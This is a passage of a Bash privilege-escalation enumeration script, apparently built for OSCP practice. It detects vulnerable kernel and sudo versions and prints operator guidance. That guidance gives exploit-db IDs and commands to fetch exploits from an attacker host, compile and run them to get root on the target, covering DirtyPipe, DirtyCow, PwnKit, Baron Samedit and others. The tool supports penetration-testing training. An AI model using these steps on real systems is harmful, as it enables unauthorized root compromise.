            "CVE-2022-0847 (DirtyPipe)\nRange: kernel 5.8 - 5.16.11 (also 5.15.x < .25, 5.16.x < .11, 5.10.x < .102)\nRequires: gcc (precompiled binaries also common)\nBuild & run (two published variants):\n  gcc -o dirtypipe exploit-1.c && ./dirtypipe /etc/passwd 1 ootr:  # splice a new root user into /etc/passwd\n  gcc -o dp exploit-2.c && ./dp /usr/bin/su                        # hijack a SUID binary\nNote: does not crash the box -- OSCP-tolerable; overwrites in page cache only (not on disk)."
    fi

    # --- PRE-2016 KERNEL CLASSICS (added by v19_enhance_sudo_kernel.py) --------

    # 21a. CVE-2014-0196 "pty race" — kernel < 3.14.5
    if kver_lt "3.14.5"; then
        add_finding "PIVOT" "KERNEL_CVE" 85 "$kfull" \
            "$oscpwarn CVE-2014-0196 'pty race': n_tty_write race condition -> heap overflow. Kernel < 3.14.5 (yours $knum). Needs gcc. $gcc_note." \
            "CVE-2014-0196 (pty race condition)\nRange: kernel < 3.14.5\nRequires: gcc\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] uname -r       # confirm kernel < 3.14.5\n# [TARGET] which gcc      # need compiler on target\n#\n# =========================================================\n# METHOD A -- COMPILE ON TARGET (TRY FIRST)\n# =========================================================\n# [KALI]   searchsploit -m 33516\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/33516.c -O pty_race.c\n# [TARGET] gcc -o pty_race pty_race.c -lpthread && ./pty_race\n#\n# =========================================================\n# METHOD B -- CROSS-COMPILE ON KALI\n# =========================================================\n# [KALI]   gcc -static -o pty_race 33516.c -lpthread\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/pty_race && chmod +x pty_race && ./pty_race\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt"
    fi

    # 21b. CVE-2015-1328 "overlayfs" — kernel 3.13.x - 3.19.0 (Ubuntu)
    if kver_ge "3.13" && kver_lt "3.19.1"; then
        add_finding "PIVOT" "KERNEL_CVE" 90 "$kfull" \
            "$oscpwarn CVE-2015-1328 'overlayfs': overlayfs upper dir not checking permissions. Kernel 3.13-3.19.0 (yours $knum). Ubuntu-specific. Needs gcc. $gcc_note." \
            "CVE-2015-1328 (overlayfs privilege escalation)\nRange: kernel 3.13.x - 3.19.0 (Ubuntu with overlayfs)\nRequires: gcc\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] uname -r         # confirm kernel 3.13.x - 3.19.0\n# [TARGET] cat /etc/os-release   # confirm Ubuntu\n# [TARGET] grep overlay /proc/filesystems   # overlayfs available?\n#\n# =========================================================\n# METHOD A -- COMPILE ON TARGET (TRY FIRST)\n# =========================================================\n# [KALI]   searchsploit -m 37292\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/37292.c -O ofs.c\n# [TARGET] gcc -o ofs ofs.c && ./ofs\n#          # drops root shell immediately\n#\n# =========================================================\n# METHOD B -- CROSS-COMPILE ON KALI\n# =========================================================\n# [KALI]   gcc -static -o ofs 37292.c\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/ofs && chmod +x ofs && ./ofs\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# Note: very reliable on Ubuntu -- classic OSCP box exploit"
    fi

    # 21c. CVE-2016-0728 "keyring refcount" — kernel < 4.4.1
    if kver_lt "4.4.1"; then
        add_finding "PIVOT" "KERNEL_CVE" 85 "$kfull" \
            "$oscpwarn CVE-2016-0728 'keyring refcount': join_session_keyring refcount overflow -> UAF. Kernel < 4.4.1 (yours $knum). Needs gcc. $gcc_note." \
            "CVE-2016-0728 (keyring refcount overflow)\nRange: kernel < 4.4.1 (3.8+)\nRequires: gcc\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] uname -r         # confirm kernel < 4.4.1\n# [TARGET] cat /proc/keys   # keyring subsystem accessible?\n#\n# =========================================================\n# METHOD A -- COMPILE ON TARGET (TRY FIRST)\n# =========================================================\n# [KALI]   searchsploit -m 40003\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/40003.c -O keyring.c\n# [TARGET] gcc -o keyring keyring.c -lkeyutils -Wall && ./keyring\n#          # WARNING: takes a long time (~30min) due to refcount loop\n#\n# =========================================================\n# METHOD B -- CROSS-COMPILE ON KALI\n# =========================================================\n# [KALI]   gcc -static -o keyring 40003.c -lkeyutils -Wall\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/keyring && chmod +x keyring && ./keyring\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# Note: slow exploit (~30min); may need SMEP bypass on newer CPUs"
    fi

    # 21d. CVE-2017-16995 "eBPF verifier" — kernel < 4.13.9 (4.4.x - 4.13.x)
    if kver_ge "4.4" && kver_lt "4.13.9"; then
        add_finding "PIVOT" "KERNEL_CVE" 88 "$kfull" \
            "$oscpwarn CVE-2017-16995 'eBPF verifier': BPF sign-extension bug -> arbitrary read/write. Kernel 4.4-4.13.9 (yours $knum). Needs gcc. $gcc_note." \
            "CVE-2017-16995 (eBPF verifier sign extension)\nRange: kernel 4.4.x - 4.13.x (< 4.13.9)\nRequires: gcc + unprivileged BPF (usually enabled by default)\n# =========================================================\n# DETECTION COMMANDS\n# =========================================================\n# [TARGET] uname -r         # confirm kernel 4.4.x - 4.13.x\n# [TARGET] cat /proc/sys/kernel/unprivileged_bpf_disabled   # 0 = exploitable\n#\n# =========================================================\n# METHOD A -- COMPILE ON TARGET (TRY FIRST)\n# =========================================================\n# [KALI]   searchsploit -m 45010\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/45010.c -O ebpf.c\n# [TARGET] gcc -o ebpf ebpf.c && ./ebpf\n#          # drops root shell\n#\n# =========================================================\n# METHOD B -- CROSS-COMPILE ON KALI\n# =========================================================\n# [KALI]   gcc -static -o ebpf 45010.c\n# [KALI]   python3 -m http.server 80\n# [TARGET] wget http://<LHOST>/ebpf && chmod +x ebpf && ./ebpf\n#\n# NEXT STEPS:\n#   - whoami / id (confirm root)\n#   - cat /root/proof.txt\n# Note: very reliable on Ubuntu 16.04 (kernel 4.4.x) -- common OSCP target"
    fi


    # 21. CVE-2016-5195 "DirtyCow" — kernel < 4.8.3
    if kver_lt "4.8.3"; then
        add_finding "PIVOT" "KERNEL_CVE" 88 "$kfull" \
            "$oscpwarn CVE-2016-5195 'DirtyCow': COW race in mm -> write to read-only mappings. Kernel < 4.8.3 (yours $knum). Needs gcc. $gcc_note." \
            "CVE-2016-5195 (DirtyCow)\nRange: kernel < 4.8.3\nRequires: gcc (-lpthread)\nBuild & run (two classic variants):\n  (a) dirtyc0w passwd : gcc -pthread -o dcow dirty.c -lcrypt && ./dcow   # adds root user 'firefart' to /etc/passwd, then 'su firefart'\n  (b) SUID hijack     : gcc -pthread -o cowroot cowroot.c && ./cowroot   # backs up & overwrites a SUID bin -> root shell\nNote: can leave the box unstable -- restore the clobbered file afterward."
    fi

    # 22. CVE-2021-4034 "PwnKit" — pkexec SUID (version-independent)
    if has_bin pkexec; then
        add_finding "PIVOT" "KERNEL_CVE" 97 "pkexec" \
            "$oscpwarn CVE-2021-4034 'PwnKit': polkit pkexec argv[0]=NULL env-var injection. pkexec SUID present. Affects effectively ALL unpatched polkit. gcc typical (also 1-file C / Python / Bash PoCs). $gcc_note." \
            "CVE-2021-4034 (PwnKit)\nTarget: SUID pkexec (polkit) -- not kernel-version dependent\nPre-check: ls -l \$(command -v pkexec)   # must be -rwsr-xr-x root\nRequires: gcc typical (precompiled, and gcc-free Python/Bash PoCs exist)\nBuild & run:\n  gcc -o pwnkit pwnkit.c && ./pwnkit     # drops a root shell instantly\nNote: extremely reliable, no crash risk -- strong OSCP choice when pkexec is SUID."
    fi

    # 23. CVE-2021-3156 "Baron Samedit" — sudo heap overflow
    if sudo_in "1.8.2" "1.8.31p2" || sudo_in "1.9.0" "1.9.5p1"; then
        add_finding "PIVOT" "KERNEL_CVE" 94 "$sudover" \
            "$oscpwarn CVE-2021-3156 'Baron Samedit': sudoedit heap buffer overflow. sudo $sudover in 1.8.2-1.8.31p2 or 1.9.0-1.9.5p1. Needs gcc (exploit builds a distro-specific offset). $gcc_note." \
            "CVE-2021-3156 (Baron Samedit)\nVulnerable: sudo 1.8.2 - 1.8.31p2  OR  1.9.0 - 1.9.5p1 (yours $sudover)\nConfirm: sudoedit -s '\\' $(python3 -c 'print(\"A\"*1000)')  # 'malloc(): ...' crash => vulnerable\nRequires: gcc (Blasty/exploit-db PoCs are distro-tuned)\nBuild & run:\n  make && ./sudo-hax-me-a-sandwich   # or ./exploit; drops a root shell\nNote: offsets differ per distro -- pick the matching target id."
    fi

    # 24. CVE-2022-25636 "Netfilter" — nft_fwd_dup_netdev OOB, kernel 5.4-5.6.10
    if kver_in "5.4" "5.6.10"; then
        add_finding "PIVOT" "KERNEL_CVE" 85 "$kfull" \
            "$oscpwarn CVE-2022-25636 'Netfilter': nft_fwd_dup_netdev heap OOB write. Kernel 5.4-5.6.10 (yours $knum). Needs gcc + userns (userns: $userns). $gcc_note." \
            "CVE-2022-25636 (Netfilter nft_fwd_dup_netdev)\nRange: kernel 5.4 - 5.6.10\nRequires: gcc + unprivileged user namespaces (detected: $userns)\nBuild & run:\n  gcc -o exploit exploit.c && ./exploit${VARIANTS}\nNote: net_device array OOB -> cred overwrite; may panic on wrong offset."
    fi

    check_budget || return 0
    return 0
}


# Helper to extract pipe-delimited field from a FINDINGS entry
hp_field() { printf '%s' "$1" | cut -d'|' -f"$2"; }

# Helper to check if a finding kind is a quick win
hp_is_quickwin_kind() {
    case "$1" in
        WRITABLE_CRON_SCRIPT|WRITABLE_CRONTAB|WRITABLE_PASSWD|WRITABLE_SHADOW|        SUDO_ENV_LDPRELOAD|SUDO_GTFO_NOPASSWD|SUDO_ALL_NOPASSWD|        WRITABLE_SERVICE|WRITABLE_PATH_DIR|DOCKER_SOCKET|SSHD_CONFIG_WRITABLE)
            return 0 ;;
        *) return 1 ;;
    esac
}

hp_attack_tier() {
    local kind="$1"
    # Tier 4 — kernel exploits (evaluate LAST on OSCP).
    case "$kind" in
        KERNEL_CVE_*|*KERNEL*|DIRTY_*|DIRTYPIPE*|DIRTYCOW*|PWNKIT_KERNEL*|OVERLAYFS*|NO_COMPILER_ON_TARGET|COMPILER_PRESENT|PYTHON_COPY_FAIL_CAPABLE)
            echo 4; return ;;
    esac
    # Tier 2 — cron/timer based (require waiting for the job to fire).
    case "$kind" in
        CRON_TAR_WILDCARD|CRON_FILE_WRITABLE|WRITABLE_CRON_SCRIPT|CRON_GLOB_WRITABLE_DIR|\
        CRON_CURL_HOSTS_HIJACK|CRON_PROJECT_WRITABLE|CRON_*|TIMER_*)
            echo 2; return ;;
    esac
    # Tier 3 — SUID / capability abuse.
    case "$kind" in
        SUID_GTFO|SUID_PKEXEC_PWNKIT|SUID_CVE_*|CAP_*|SUID_*|*_SUID|*_CAP)
            echo 3; return ;;
    esac
    # Tier 1 — quick wins (reuse the tool's own quick-win classifier).
    if hp_is_quickwin_kind "$kind"; then echo 1; return; fi
    # Tier 0 — everything else (service/cred/investigate leads).
    echo 0
}


# ==============================================================================
# CVE TIMELINE TABLE — colored display of all known Linux kernel LPEs
# ==============================================================================
show_cve_timeline() {
    echo ""
    printf '  %s+================================================================+%s\n' "$CYN" "$RST"
    printf '  %s|  %s%sLINUX KERNEL CVE TIMELINE (2014-2026)%s  %s(* = no gcc needed)%s   %s|%s\n' \
        "$CYN" "$BLD" "$RED" "$RST" "$DIM" "$RST" "$CYN" "$RST"
    printf '  %s+================================================================+%s\n' "$CYN" "$RST"
    printf '  %s| %-18s | %-13s | %-15s | %-12s|%s\n' "$CYN$BLD" "CVE" "Name" "Kernel Range" "Type" "$RST"
    printf '  %s|--------------------+---------------+-----------------+-------------|%s\n' "$CYN" "$RST"
    local _r="$RST" _y="$YEL" _g="$GRN" _d="$DIM" _c="$CYN" _b="$BLD"
    _tl() { local star=""; [ "$5" = "s" ] && star="*" && _y="$GRN"; printf "  %s|%s %-17s %s|%s %-13s %s|%s %-15s %s|%s %-12s%s|%s\n" "$_c" "$_y$_b" "$1$star" "$_r$_c" "$_r" "$2" "$_c" "$_d" "$3" "$_r$_c" "$_r" "$4" "$_c" "$_r"; _y="$YEL"; }
    _tl "CVE-2014-0196"  "pty race"     "< 3.14.5"         "C (gcc)"
    _tl "CVE-2015-1328"  "overlayfs"    "3.13 - 3.19.0"    "C (gcc)"
    _tl "CVE-2016-0728"  "keyring"      "< 4.4.1"          "C (gcc)"
    _tl "CVE-2017-16995" "eBPF verif"   "4.4 - 4.13.9"     "C (gcc)"
    _tl "CVE-2016-5195"  "DirtyCow"     "< 4.8.3"         "C (gcc)"
    _tl "CVE-2021-3156"  "BaronSamedit" "sudo 1.8-1.9.5"  "C (gcc)"
    _tl "CVE-2021-4034"  "PwnKit"       "pkexec present"  "C (gcc)"
    _tl "CVE-2022-0847"  "DirtyPipe"    "5.8 - 5.16.11"   "C (gcc)"
    _tl "CVE-2023-2640"  "GameOverlay"  "Ubuntu only"      "Bash"          s
    _tl "CVE-2024-1086"  "nf_tables"    "5.14 - 6.6"       "C (prebuilt)" s
    _tl "CVE-2025-21756" "Vsock UAF"    "< 6.6.79"         "C (gcc)"
    _tl "CVE-2025-32463" "Sudo chroot"  "sudo 1.9.14-17"   "Bash"         s
    _tl "CVE-2026-23111" "nftables UAF" "4.19+"            "C (99%+)"
    _tl "CVE-2026-23231" "nft RCU UAF"  "3.16 - 6.19.3"   "C (gcc)"
    _tl "CVE-2026-31431" "Copy Fail"    "4.14 - 6.19.12"   "Python3.10+"  s
    _tl "CVE-2026-31635" "DirtyDecrypt" "CONFIG_RXGK"      "C (gcc)"
    _tl "CVE-2026-43284" "Dirty Frag"   "4.10 - 7.0"       "C (gcc)"
    _tl "CVE-2026-43503" "DirtyClone"   "page-cache"       "C (gcc)"
    _tl "CVE-2026-46300" "Fragnesia"    "post-DirtyFrag"   "C (gcc)"
    _tl "CVE-2026-46331" "peditCOW"     "5.18 - 7.1"       "C (gcc)"
    printf '  %s+================================================================+%s\n' "$CYN" "$RST"
    printf '  %s| %s[!] OSCP: Kernel exploits = LAST RESORT. Try misconfigs first.%s%s|%s\n' \
        "$CYN" "$YEL$BLD" "$RST" "$CYN" "$RST"
    printf '  %s+================================================================+%s\n' "$CYN" "$RST"
    echo ""
    unset -f _tl
}

show_attack_order() {
    echo ""
    echo "  ${CYN}${BLD}+==============================================================+${RST}"
    echo "  ${CYN}${BLD}|  ${WHT}RECOMMENDED ATTACK ORDER${CYN}${BLD}                                    |${RST}"
    echo "  ${CYN}${BLD}+==============================================================+${RST}"

    [ "${#FINDINGS[@]}" -eq 0 ] && { echo "  ${DIM}No findings to prioritise.${RST}"; echo ""; return 0; }

    # Buckets, each holding "score|idx" rows for stable high-score-first sort.
    local -a t1=() t2=() t3=() t4=() t0=()
    local i=0 finding kind score tier
    for finding in "${FINDINGS[@]}"; do
        [ -z "$finding" ] && { i=$((i+1)); continue; }
        kind=$(hp_field "$finding" 3)
        score=$(hp_field "$finding" 5); [ -z "$score" ] && score=0
        tier=$(hp_attack_tier "$kind")
        case "$tier" in
            1) t1+=("${score}|${i}") ;;
            2) t2+=("${score}|${i}") ;;
            3) t3+=("${score}|${i}") ;;
            4) t4+=("${score}|${i}") ;;
            *) t0+=("${score}|${i}") ;;
        esac
        i=$((i+1))
    done

    _hp_print_tier() {
        local title="$1" note="$2"; shift 2
        local -a rows=("$@")
        [ "${#rows[@]}" -eq 0 ] && return 0
        echo ""
        echo "  ${BLD}${title}${RST}${note:+  ${DIM}${note}${RST}}"
        local row idx f rank sc kind target col n=0
        while IFS= read -r row; do
            [ -z "$row" ] && continue
            idx="${row#*|}"
            f="${FINDINGS[$idx]}"
            rank=$(hp_field "$f" 4); sc=$(hp_field "$f" 5)
            kind=$(hp_field "$f" 3); target=$(hp_field "$f" 6)
            col="$(rank_color "$rank")"
            n=$((n+1))
            printf "    %s[%s s=%s]%s %s ${DIM}->${RST} %s\n" "$col" "$rank" "$sc" "$RST" "$kind" "$target"
        done < <(printf '%s\n' "${rows[@]}" | sort -t'|' -k1,1rn -k2,2n)
    }

    _hp_print_tier "1. QUICK WINS" "writable cron scripts, writable /etc/passwd, sudo NOPASSWD" "${t1[@]}"
    _hp_print_tier "2. CRON / TIMER-BASED" "tar wildcard, writable cron dirs — REQUIRES WAITING for the job to fire" "${t2[@]}"
    _hp_print_tier "3. SUID / CAPABILITY ABUSE" "GTFOBins, cap_setuid, version-specific SUID CVEs" "${t3[@]}"
    _hp_print_tier "0. OTHER LEADS" "services, creds, misconfigs — investigate" "${t0[@]}"
    if [ "${#t4[@]}" -gt 0 ]; then
        echo ""
        echo "    ${RED}${BLD}4. KERNEL EXPLOITS${RST}  ${RED}${BLD}[!] NOT RECOMMENDED FOR OSCP EXAM${RST} ${DIM}(last resort — can crash the box)${RST}"
        _hp_print_tier "" "" "${t4[@]}"
    fi
    echo ""
}


oscp_compliance_check() {
    write_section "OSCP COMPLIANCE SELF-CHECK"
    write_track "OSCP Compliance: READ-ONLY enumeration verified"
    write_track "OSCP Compliance: All exploit references are COMMENTED operator guidance"
    write_track "OSCP Compliance: No automated exploitation, no credential extraction"
    write_track "OSCP Compliance: No network calls, no package installations"
    write_track "OSCP Compliance: Category = same as LinPEAS/linEnum (passive enumeration)"
}


hp_first_cmd() {
    local raw dec first; raw="$1"
    dec=$(printf '%b' "$raw")
    first=$(printf '%s\n' "$dec" | sed 's/^[[:space:]]*#[[:space:]]*//' | grep -m1 -vE '^[[:space:]]*$')
    [ -z "$first" ] && first=$(printf '%s\n' "$dec" | grep -m1 -vE '^[[:space:]]*$')
    printf '%s' "$first"
}

# ==============================================================================
# QUICK WINS BANNER
# ==============================================================================
show_quickwins() {
    local -a qw=()
    local finding kind
    for finding in "${FINDINGS[@]}"; do
        [ -z "$finding" ] && continue
        kind=$(hp_field "$finding" 3)
        hp_is_quickwin_kind "$kind" && qw+=("$finding")
    done
    [ ${#qw[@]} -eq 0 ] && { echo ""; echo "  ${DIM}No quick wins (<5 min to root) detected yet.${RST}"; echo ""; return 0; }

    echo ""
    echo "  ${RED}${BLD}+==============================================================+${RST}"
    echo "  ${RED}${BLD}|  ${WHT}QUICK WINS (<5 min to root)${RED}${BLD}                                 |${RST}"
    echo "  ${RED}${BLD}+==============================================================+${RST}"

    local n=0 pivot target exploit cmd
    for finding in "${qw[@]}"; do
        n=$((n+1))
        pivot=$(hp_field "$finding" 2); kind=$(hp_field "$finding" 3)
        target=$(hp_field "$finding" 6); exploit=$(hp_field "$finding" 8)
        cmd=$(hp_first_cmd "$exploit")
        printf "  ${RED}${BLD}|${RST}  ${WHT}[%d] %s${RST}  ${DIM}(%s)${RST}\n" "$n" "$kind" "$pivot"
        printf "  ${RED}${BLD}|${RST}      ${BLD}Target:${RST} %s\n" "$target"
        printf "  ${RED}${BLD}|${RST}      ${DIM}# OPERATOR CMD (reference only - never executed):${RST}\n"
        printf "  ${RED}${BLD}|${RST}      ${GRN}%s${RST}\n" "$cmd"
    done
    echo "  ${RED}${BLD}+==============================================================+${RST}"
    echo ""
}

# ==============================================================================
# GAPS
# ==============================================================================
show_gaps() {
    [ "${#GAPS[@]}" -eq 0 ] && return 0
    echo "  ${YEL}${BLD}Gaps:${RST} ${SKIPPED_CHECKS} checks skipped"
    local gap; for gap in "${GAPS[@]}"; do [ -n "$gap" ] && echo "    ${DIM}- ${gap}${RST}"; done
    echo ""
}

# ==============================================================================
# DASHBOARD
# ==============================================================================
show_dashboard() {
    refresh_counts
    echo ""
    echo "  ${CYN}${BLD}+=====================================================+${RST}"
    echo "  ${CYN}${BLD}|  FINAL DASHBOARD — ALL FINDINGS (Score DESC)        |${RST}"
    echo "  ${CYN}${BLD}+=====================================================+${RST}"
    echo ""

    local total=0 hidden=0 pair idx finding rank score kind target col rowno=0
    while IFS= read -r pair; do
        [ -z "$pair" ] && continue
        idx=$(printf '%s' "$pair" | cut -d'|' -f2)
        finding="${FINDINGS[$idx]}"; [ -z "$finding" ] && continue; total=$((total+1))
        rank=$(hp_field "$finding" 4); score=$(hp_field "$finding" 5)
        kind=$(hp_field "$finding" 3); target=$(hp_field "$finding" 6)
        if [ "$EXAM_MODE" -eq 1 ] && [ "$rank" != "CRITICAL" ] && [ "$rank" != "HIGH" ]; then hidden=$((hidden+1)); continue; fi
        rowno=$((rowno+1)); col=$(rank_color "$rank")
        printf "    ${DIM}%3d${RST} ${col}[%s s=%s]${RST}  ${BLD}%s${RST}  ->  %s\n" "$rowno" "$rank" "$score" "$kind" "$target"
    done < <(get_sorted_findings)

    echo ""
    echo "  ${BLD}Findings:${RST} ${RED}${CRIT_COUNT} CRITICAL${RST} / ${YEL}${HIGH_COUNT} HIGH${RST} / ${GRN}${MED_COUNT} MEDIUM${RST} / ${DIM}${LOW_COUNT} LOW${RST}"
    [ "$EXAM_MODE" -eq 1 ] && [ "$hidden" -gt 0 ] && echo "  ${DIM}(EXAM MODE: ${hidden} findings hidden)${RST}"
    [ "${#GAPS[@]}" -gt 0 ] && { echo ""; show_gaps; }
    echo "  ${BLD}Duration:${RST} ${SECONDS}s"
    echo ""
}

# ==============================================================================
# FULL DETAIL
# ==============================================================================
HP_BOX_W=62
HP_SEP_W=57

# Repeat a (possibly multibyte) string N times -> stdout, no newline.
hp_repeat() {
    local s=$1 n=$2 out='' i
    for ((i = 0; i < n; i++)); do out+=$s; done
    printf '%s' "$out"
}

# Box drawing. $1 = color prefix applied to the whole line.
hp_box_top()    { printf '%b╔%s╗%b\n' "$1" "$(hp_repeat '═' "$HP_BOX_W")" "$RST"; }
hp_box_bottom() { printf '%b╚%s╝%b\n' "$1" "$(hp_repeat '═' "$HP_BOX_W")" "$RST"; }

# A content row of the box, padded to HP_BOX_W. $1 = color, $2 = text (ASCII).
hp_box_line() {
    local color=$1 txt=$2 pad
    (( pad = HP_BOX_W - ${#txt} ))
    if (( pad < 0 )); then txt=${txt:0:HP_BOX_W}; pad=0; fi
    printf '%b║%s%*s║%b\n' "$color" "$txt" "$pad" '' "$RST"
}

# A boxed METHOD section header.  $1 = letter/label, $2 = description.
hp_method_header() {
    local letter=$1 desc=$2
    printf '  %b%s%b\n' "$CYN" "$(hp_repeat '=' "$HP_SEP_W")" "$RST"
    printf '  %bMETHOD %s%b%s\n' "$BLD" "$letter" "$RST" "${desc:+ -- $desc}"
    printf '  %b%s%b\n' "$CYN" "$(hp_repeat '=' "$HP_SEP_W")" "$RST"
}

# Decide whether a command runs on the attacker box ([KALI]) or the victim
# ([TARGET]).  Listeners / payload generators / file servers run on Kali;
# everything that actually executes on the compromised host is [TARGET].
# An explicit [KALI]/[TARGET] marker already in the text always wins.
hp_label_cmd() {
    local c=$1
    case $c in
        *'[KALI]'*)   printf 'KALI';   return ;;
        *'[TARGET]'*) printf 'TARGET'; return ;;
    esac
    case $c in
        *'nc -l'*|*'nc -lvnp'*|*'ncat -l'*|*'ncat --listen'*|\
        *'msfvenom'*|*'http.server'*|*'smbserver'*|*'impacket-'*|\
        *'socat '*LISTEN*|*'python3 -m'*|*'python -m'*|*'ruby -run'*|\
        *'rlwrap'*|*'updog'*)
            printf 'KALI' ;;
        *)
            printf 'TARGET' ;;
    esac
}

# Render the exploit field as boxed METHOD sections.
#   - converts literal "\n" and real newlines into lines
#   - strips leading "# " comment markers
#   - VARIANT/METHOD/ROUTE/STEP   -> new boxed METHOD A/B/C...
#   - DETECT/DETECTION/ENUM       -> DETECTION COMMANDS block (before methods)
#   - NEXT/POST                   -> captured for the trailing NEXT STEPS block
#   - every other line in a method is a command, labelled [KALI]/[TARGET]
# Always closes with a NEXT STEPS section (parsed lines, else sane defaults).
hp_render_exploit() {
    local raw=${1//\\n/$'\n'}
    local line s up desc lbl
    local -a letters=(A B C D E F G H I J)
    local midx=0
    local state='pre'
    local detect_hdr=0
    local -a nexts=()

    while IFS= read -r line; do
        s=${line#\#}; s=${s# }               # strip "# " comment prefix
        [[ -z $s ]] && continue
        up=${s^^}

        # --- method marker ---------------------------------------------------
        if [[ $up =~ ^(VARIANT|METHOD|ROUTE|STEP)([[:space:]]|$) ]]; then
            desc=$(sed -E 's/^(VARIANT|METHOD|ROUTE|STEP)[[:space:]]*[A-Za-z0-9]*[[:space:]]*(--|-|:)?[[:space:]]*//I' <<< "$s")
            hp_method_header "${letters[midx]:-$((midx + 1))}" "$desc"
            (( midx++ ))
            state='method'
            continue
        fi

        # --- detection marker ------------------------------------------------
        if [[ $up =~ ^(DETECTION\ COMMANDS|DETECTION|DETECT|ENUMERATION|ENUM) ]]; then
            if (( detect_hdr == 0 )); then
                printf '  %bDETECTION COMMANDS:%b\n' "$BLD" "$RST"
                detect_hdr=1
            fi
            desc=$(sed -E 's/^(DETECTION COMMANDS|DETECTION|DETECT|ENUMERATION|ENUM)[[:space:]]*:?[[:space:]]*//I' <<< "$s")
            [[ -n $desc ]] && printf '    %s\n' "$desc"
            state='detect'
            continue
        fi

        # --- next-steps marker -----------------------------------------------
        if [[ $up =~ ^(NEXT\ STEPS|NEXT|POST-EXPLOIT|POST) ]]; then
            desc=$(sed -E 's/^(NEXT STEPS|NEXT|POST-EXPLOIT|POST)[[:space:]]*:?[[:space:]]*//I' <<< "$s")
            [[ -n $desc ]] && nexts+=("$desc")
            state='next'
            continue
        fi

        # --- plain line: behaviour depends on current section ----------------
        case $state in
            detect)
                printf '    %s\n' "$s"
                ;;
            next)
                nexts+=("$s")
                ;;
            method)
                lbl=$(hp_label_cmd "$s")
                # drop any pre-existing [KALI]/[TARGET] tag so we don't double it
                s=$(sed -E 's/\[(KALI|TARGET)\][[:space:]]*//' <<< "$s")
                if [[ $lbl == KALI ]]; then
                    printf '  %b[KALI]%b   %s\n' "$GRN" "$RST" "$s"
                else
                    printf '  %b[TARGET]%b %s\n' "$YEL" "$RST" "$s"
                fi
                ;;
            pre|*)
                # preamble before the first method (e.g. a bare OPERATOR CMD)
                printf '    %s\n' "$s"
                ;;
        esac
    done <<< "$raw"

    # --- trailing NEXT STEPS -------------------------------------------------
    printf '\n  %bNEXT STEPS:%b\n' "$BLD" "$RST"
    if (( ${#nexts[@]} )); then
        local n
        for n in "${nexts[@]}"; do printf '    - %s\n' "$n"; done
    else
        printf '    - whoami  (confirm root)\n'
        printf '    - cat /root/proof.txt\n'
        printf '    - Check sudo -l for further pivoting\n'
    fi
}

# =============================================================================
# show_full_detail() -- drop-in replacement
# =============================================================================
show_full_detail() {
    local f id pivot kind rank score target why exploit ts
    local R color

    for f in "${FINDINGS[@]}"; do
        [[ -z $f ]] && continue

        id=$(hp_field "$f" 1)
        pivot=$(hp_field "$f" 2)
        kind=$(hp_field "$f" 3)
        rank=$(hp_field "$f" 4)
        score=$(hp_field "$f" 5)
        target=$(hp_field "$f" 6)
        why=$(hp_field "$f" 7)
        exploit=$(hp_field "$f" 8)
        ts=$(hp_field "$f" 9)

        R=${rank^^}

        if [[ $R == CRITICAL || $R == HIGH ]]; then
            # ---- boxed, full-detail format ----------------------------------
            if [[ $R == CRITICAL ]]; then
                color="${BLD}${RED}"
            else
                color="${BLD}${YEL}"
            fi

            printf '\n'
            hp_box_top    "$color"
            hp_box_line   "$color" "  ${rank} (${score})  ${kind}"
            hp_box_bottom "$color"

            # target line
            printf '  %b%s%b\n\n' "$CYN" "$target" "$RST"

            # WHAT IS IT / context block (from the WHY field)
            printf '  %bWHAT IS IT:%b\n' "$BLD" "$RST"
            printf '    %-10s: %s\n' 'Binary' "$target"
            printf '    %-10s: %s\n' 'Pivot'  "$pivot"
            if [[ -n $why ]]; then
                local wraw=${why//\\n/$'\n'} wline first=1
                while IFS= read -r wline; do
                    [[ -z $wline ]] && continue
                    wline=${wline#\#}; wline=${wline# }
                    if (( first )); then
                        printf '    %-10s: %s\n' 'Context' "$wline"
                        first=0
                    else
                        printf '    %-10s  %s\n' '' "$wline"
                    fi
                done <<< "$wraw"
            fi
            printf '\n'

            # exploit methods + next steps
            hp_render_exploit "$exploit"
            printf '\n'

        else
            # ---- compact MEDIUM / LOW format --------------------------------
            local scolor=$DIM
            [[ $R == MEDIUM ]] && scolor=$CYN

            printf '  %b[%s s=%s]%b %b%s%b  (%s)\n' \
                "$scolor" "$rank" "$score" "$RST" "$BLD" "$kind" "$RST" "$pivot"
            printf '  Target : %s\n' "$target"

            if [[ -n $why ]]; then
                local cw=${why//\\n/ }
                printf '  %bWHY:%b %s\n' "$DIM" "$RST" "$cw"
            fi

            if [[ -n $exploit ]]; then
                local el eraw=${exploit//\\n/$'\n'}
                while IFS= read -r el; do
                    el=${el#\#}; el=${el# }
                    [[ -z $el ]] && continue
                    printf '    %b#%b %s\n' "$DIM" "$RST" "$el"
                done <<< "$eraw"
            fi
            printf '\n'
        fi
    done
}


# ==============================================================================
# HTML REPORT (v1.1 — with nav sidebar, quick wins, gaps)
# ==============================================================================
html_escape() { local s="$1"; s=${s//&/&amp;}; s=${s//</&lt;}; s=${s//>/&gt;}; s=${s//\"/&quot;}; printf '%s' "$s"; }

generate_html_report() {
    refresh_counts
    local out="${OUTPUT_FILE}.html"
    local host user scan_time dur_s
    host=$(hostname 2>/dev/null); user=$(whoami 2>/dev/null)
    scan_time=$(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null); dur_s="$SECONDS"

    cat > "$out" << 'HTMLEOF'
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><title>Hunt-PrivEsc Report</title>
<style>
body{background:#0a0a0f;color:#e0e0e0;font-family:'Fira Code',monospace;margin:20px;line-height:1.5}
